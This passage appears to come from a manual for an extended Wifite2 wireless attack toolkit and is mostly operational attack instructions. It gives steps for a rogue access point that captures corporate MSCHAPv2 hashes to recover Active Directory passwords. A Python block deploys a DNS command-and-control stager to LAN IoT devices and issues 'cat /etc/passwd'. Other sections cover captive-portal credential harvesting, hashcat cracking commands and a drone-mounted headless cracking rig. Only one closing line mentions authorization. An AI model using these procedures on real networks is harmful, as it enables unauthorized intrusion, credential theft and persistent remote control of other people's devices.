1. Detect 802.1X networks (RSN IE with EAPOL auth)
2. Spin up `hostapd-wpe` rogue AP matching ESSID + channel
3. Wait for corporate laptop to auto-probe and connect
4. Force EAP downgrade: PEAP → MSCHAPv2
5. Capture hashes: `CORP\alice::aabbcc...` format
6. Crack with asleap or hashcat `-m 5600`
7. Recover Active Directory password

## DNS C2 Post-Exploitation

After cracking a network, automatically attempt persistence:
```python
from wifite.util.dns_tunnel import DNSC2Client, NetworkScanner, generate_session_id

# 1. Scan LAN for IoT targets
targets = NetworkScanner.scan_iot_targets('192.168.1.0/24')

# 2. Generate stager
sid = generate_session_id(bssid, essid)
stager = DNSC2Client.generate_stager('c2.yourdomain.com', sid)

# 3. Deploy
for t in targets:
    DNSC2Client.deploy_to_target(t['ip'], stager, method=t['service'])

# 4. Start C2 server (on your machine with public DNS)
from wifite.util.dns_tunnel import DNSC2Server
server = DNSC2Server('c2.yourdomain.com', port=53)
server.start()

# 5. Send commands interactively
server.send_command(sid, 'cat /etc/passwd')
```

## GPS Wardriving

```bash
# With USB GPS dongle:
sudo python3 wifite.py --gps --warmap-port 8081

# Without GPS (logs networks without coordinates):
sudo python3 wifite.py --gps  # SimulatedGPS auto-selected

# View map:
# http://localhost:8081
```

**Export after session:**
```bash
python3 -c "
from wifite.util.wardriver import Wardriver
wd = Wardriver()
wd.export_kml('/tmp/wardriving.kml')  # Google Earth
wd.export_csv('/tmp/wardriving.csv')  # Wigle.net upload
"
```

---

# PART XI — DATA & RESULTS

## Where Everything Is Saved

| Data | Path | Format |
|------|------|--------|
| Cracked passwords | `./cracked.txt` | Text |
| Handshake captures | `~/.wifite/*.cap` | pcap |
| PMKID hashes | `~/.wifite/*.hc22000` | hashcat |
| WPE hashes | `~/.wifite/wpe_*.txt` | hashcat -m 5600 |
| Portal creds | `~/.wifite/captured_creds.jsonl` | JSON lines |
| Wardriving DB | `~/.wifite/wardriver.db` | SQLite |
| ML history | `~/.wifite/ml_strategy.db` | SQLite |
| Headless log | `~/.wifite/headless.log` | Text |
| Headless results | `~/.wifite/headless_results.jsonl` | JSON lines |

## Export Formats

**KML (Google Earth / GPS devices):**
```bash
python3 -c "from wifite.util.wardriver import Wardriver; Wardriver().export_kml('/tmp/out.kml')"
```

**CSV (Wigle.net):**
```bash
python3 -c "from wifite.util.wardriver import Wardriver; Wardriver().export_csv('/tmp/out.csv')"
```

**Via REST API:**
```bash
curl http://localhost:8080/api/export/kml -o wardriver.kml
curl http://localhost:8080/api/export/csv -o wardriver.csv
```

## Working with Captured Data

**Transfer captures to another machine for offline crack:**
```bash
# Compress all captures
tar czf captures_$(date +%Y%m%d).tar.gz ~/.wifite/*.hc22000

# Send
scp captures_*.tar.gz user@gpu-rig:/crack/

# Crack on GPU rig
cd /crack
hashcat -m 22000 *.hc22000 /path/to/wordlist.txt -w 4
```

**Re-crack with new wordlist:**
```bash
python3 wifite.py --crack ~/.wifite/HomeNetwork.hc22000 --dict new_wordlist.txt
```

**View captured credentials:**
```bash
cat ~/.wifite/captured_creds.jsonl | python3 -m json.tool
# Output:
# {"time": "2026-03-01T21:55:00", "essid": "Corp-Guest",
#  "email": "alice@corp.com", "password": "Passw0rd!"}
```

---

# PART XII — MAINTENANCE

## Update Schedule

| Task | Frequency |
|------|-----------|
| `apt upgrade` (all tools) | Before each engagement |
| Wordlist refresh | Monthly |
| Pixie Dust OUI list | When new CVEs released |
| GPU drivers | When kernel updates |
| RTL8812AU DKMS driver | After every kernel update |
| Wifite2 `git pull` | Weekly or before engagement |

## Database Cleanup

```bash
# ML database stats
sqlite3 ~/.wifite/ml_strategy.db \
  "SELECT attack_type, ROUND(AVG(success)*100,1) win_pct, COUNT(*) n FROM attack_history GROUP BY attack_type;"

# Wardriving stats
sqlite3 ~/.wifite/wardriver.db \
  "SELECT encryption, COUNT(*) FROM networks GROUP BY encryption;"

# Clear and reset
rm ~/.wifite/ml_strategy.db   # reset ML (loses learned data)
rm ~/.wifite/wardriver.db      # clear wardriving history
```

## Adapter & Driver Updates

```bash
# After kernel update, rebuild DKMS drivers:
sudo dkms autoinstall

# Or manually:
cd ~/rtl8812au && sudo make dkms_install

# Verify:
modinfo 8812au | grep verfied
aireplay-ng --test wlan1mon  # Injection is working?
```

---

# PART XIII — TROUBLESHOOTING

## Diagnostic Checklist

```bash
# Check all tools exist
which airodump-ng aireplay-ng hashcat hcxdumptool hcxpcapngtool reaver

# Check interface
iwconfig

# Check monitor mode
iwconfig wlan1mon | grep Mode  # should say Mode:Monitor

# Check injection
sudo aireplay-ng --test wlan1mon

# Check Python modules
python3 -c "import fastapi; import scapy; print('OK')"

# Check hashcat GPU
hashcat -I
hashcat -b -m 22000  # benchmark
```

## Common Errors

| Error | Cause | Fix |
|-------|-------|-----|
| `No such interface wlan1mon` | Monitor mode not started | `airmon-ng start wlan1` |
| `Failed to get channel` | Interface on wrong channel | Airodump handles this, restart it |
| `PMKID: no captures` | hcxdumptool version changed flags | Check `hcxdumptool --help` |
| `hashcat: No devices found` | GPU driver issue | `hashcat -I` → install CUDA/ROCm |
| `FastAPI not installed` | Missing Python dep | `pip3 install fastapi uvicorn` |
| `hostapd-wpe: cert error` | Missing TLS certs | `hostapd-wpe -s` generates certs |
| `GPS: no fix` | Device not connected or gpsd off | `systemctl start gpsd` |
| `Injection not working` | Wrong adapter (chipset) | Use Alfa AWUS036ACH or similar |
| `WPA-Enterprise: waiting...` | No clients probing | Be in building with corporate laptops |
| `SDR: Device not found` | HackRF not plugged | `hackrf_info`, check USB |

---

# PART XIV — REAL-WORLD SCENARIOS

## Scenario 1: Home Network Audit

```bash
# Simple: scan, let AI pick attack, crack
sudo python3 wifite.py --wpa2 --kill

# If weak signal, increase patience
sudo python3 wifite.py --wpa2 --kill --attack-min-power -80

# View results
cat cracked.txt
```

**Expected timeline:**
- WPS Pixie (if applicable): 0–30 seconds
- PMKID + ESSID wordlist guess: 1–5 minutes
- PMKID + rockyou: 10–30 seconds (GPU)
- Handshake + wordlist: depends on wordlist + GPU

## Scenario 2: Corporate Pentest

```bash
# Run dashboard for team visibility
sudo python3 wifite.py --web --web-port 8080 --kill

# In another terminal: specifically target WPA-Enterprise
sudo python3 wifite.py --wpa-enterprise --all

# Meanwhile, deploy evil twin on a different adapter
sudo python3 wifite.py --portal-clone --bssid CC:DD:EE:FF:00:11
```

**Expected results:**
- MSCHAPv2 hashes from connecting corporate laptops
- Portal credential capture from less-aware users
- Active Directory password recovery via `hashcat -m 5600`

## Scenario 3: Wardriving Campaign

```bash
# Setup
sudo python3 wifite.py \
    --web --web-port 8080 \
    --gps --warmap-port 8081 \
    --all --no-deauth \   # passive only while driving
    --kill

# Open warmap on phone: http://192.168.1.100:8081
# Drive — map updates in real time as new APs are logged

# After drive, export:
python3 -c "
from wifite.util.wardriver import Wardriver
wd = Wardriver()
wd.export_kml('/tmp/wardriving.kml')
wd.export_csv('/tmp/wardriving.csv')
"
# Upload wardriving.csv to Wigle.net
```

## Scenario 4: Drone Survey

```bash
# Raspberry Pi setup — runs at boot, GPIO button trigger

# 1. Install service
python3 -c "from wifite.util.headless_mode import generate_systemd_service; generate_systemd_service(interface='wlan1')"
sudo systemctl enable wifite-headless

# 2. Wire GPIO
# PIN 17 → button → GND  (START)
# PIN 22 → 220Ω → green LED → GND  (SCANNING indicator)
# PIN 23 → 220Ω → red LED → GND    (CRACK SUCCESS indicator)

# 3. Fly drone, press button when over target building
# Pi lights green LED → starts scan
# When password cracked → LED flashes, webhook fires

# 4. After flight, collect results:
ssh pi@192.168.1.x
cat ~/.wifite/headless_results.jsonl
cat cracked.txt
```

---

# PART XV — QUICK REFERENCE

## Cheat Sheet

```bash
# SCAN ALL, AI PICKS ATTACK
sudo python3 wifite.py --all --kill

# PASSIVE ONLY (no injection, stealth max)
sudo python3 wifite.py --pmkid --no-deauth --kill

# WPS ONLY (fast wins)
sudo python3 wifite.py --wps --kill

# WEP (trivial, maybe legacy network found)
sudo python3 wifite.py --wep

# CORPORATE NETWORK (802.1X)
sudo python3 wifite.py --wpa-enterprise --bssid AA:BB:CC:DD:EE:FF

# DASHBOARD + GPS WARDRIVING
sudo python3 wifite.py --all --web --gps --kill

# MULTI-ADAPTER SWARM (3+ adapters)
sudo python3 wifite.py --swarm --all --kill

# HEADLESS RASPBERRY PI
sudo python3 wifite.py --headless --gpio --webhook https://hooks.slack.com/...

# CRACK EXISTING CAPTURE
sudo python3 wifite.py --crack ~/.wifite/HomeNetwork.hc22000 --dict rockyou.txt

# SHOW ALL PREVIOUSLY CRACKED
python3 wifite.py --cracked

# OSINT WORDLIST FOR TARGET
python3 -c "
from wifite.util.osint_wordlist import OSINTWordlistGenerator
path = OSINTWordlistGenerator('TP-Link_Abcd', 'AA:BB:CC:DD:EE:FF').generate()
print(open(path).read()[:500])
"

# ML BRAIN DIRECT TEST
python3 -c "
from wifite.util.ml_strategy import AttackBrain
class T:
    bssid='AA:BB:CC:DD:EE:FF'; essid='TP-Link'; encryption='WPA2'
    power=-60; wps='2.0'; clients=['c1','c2']
rec = AttackBrain().recommend(T())
rec.display()
"
```

### File locations cheat sheet
```
cracked.txt                         → recovered Wi-Fi passwords
~/.wifite/captured_creds.jsonl      → portal credential captures
~/.wifite/wpe_*.txt                 → WPA-Enterprise MSCHAPv2 hashes
~/.wifite/wardriver.db              → GPS wardriving SQLite
~/.wifite/ml_strategy.db            → AI attack history
~/.wifite/*.hc22000                 → hashcat-format captures
~/.wifite/headless.log              → daemon log
```

### Hashcat manual crack cheat sheet
```bash
# WPA/WPA2 (PMKID or handshake)
hashcat -m 22000 hash.hc22000 wordlist.txt -w 4

# WPA-Enterprise MSCHAPv2
hashcat -m 5600 wpe_hashes.txt wordlist.txt -w 4

# With rules (more coverage)
hashcat -m 22000 hash.hc22000 wordlist.txt -r best64.rule -w 4

# Mask attack (8-digit numeric PIN)
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d -w 4

# Benchmark GPU
hashcat -b -m 22000
```

---

*Wifite2 2026 — Built for professionals by professionals.*  
*Always test only on networks you own or have explicit authorization to test.*
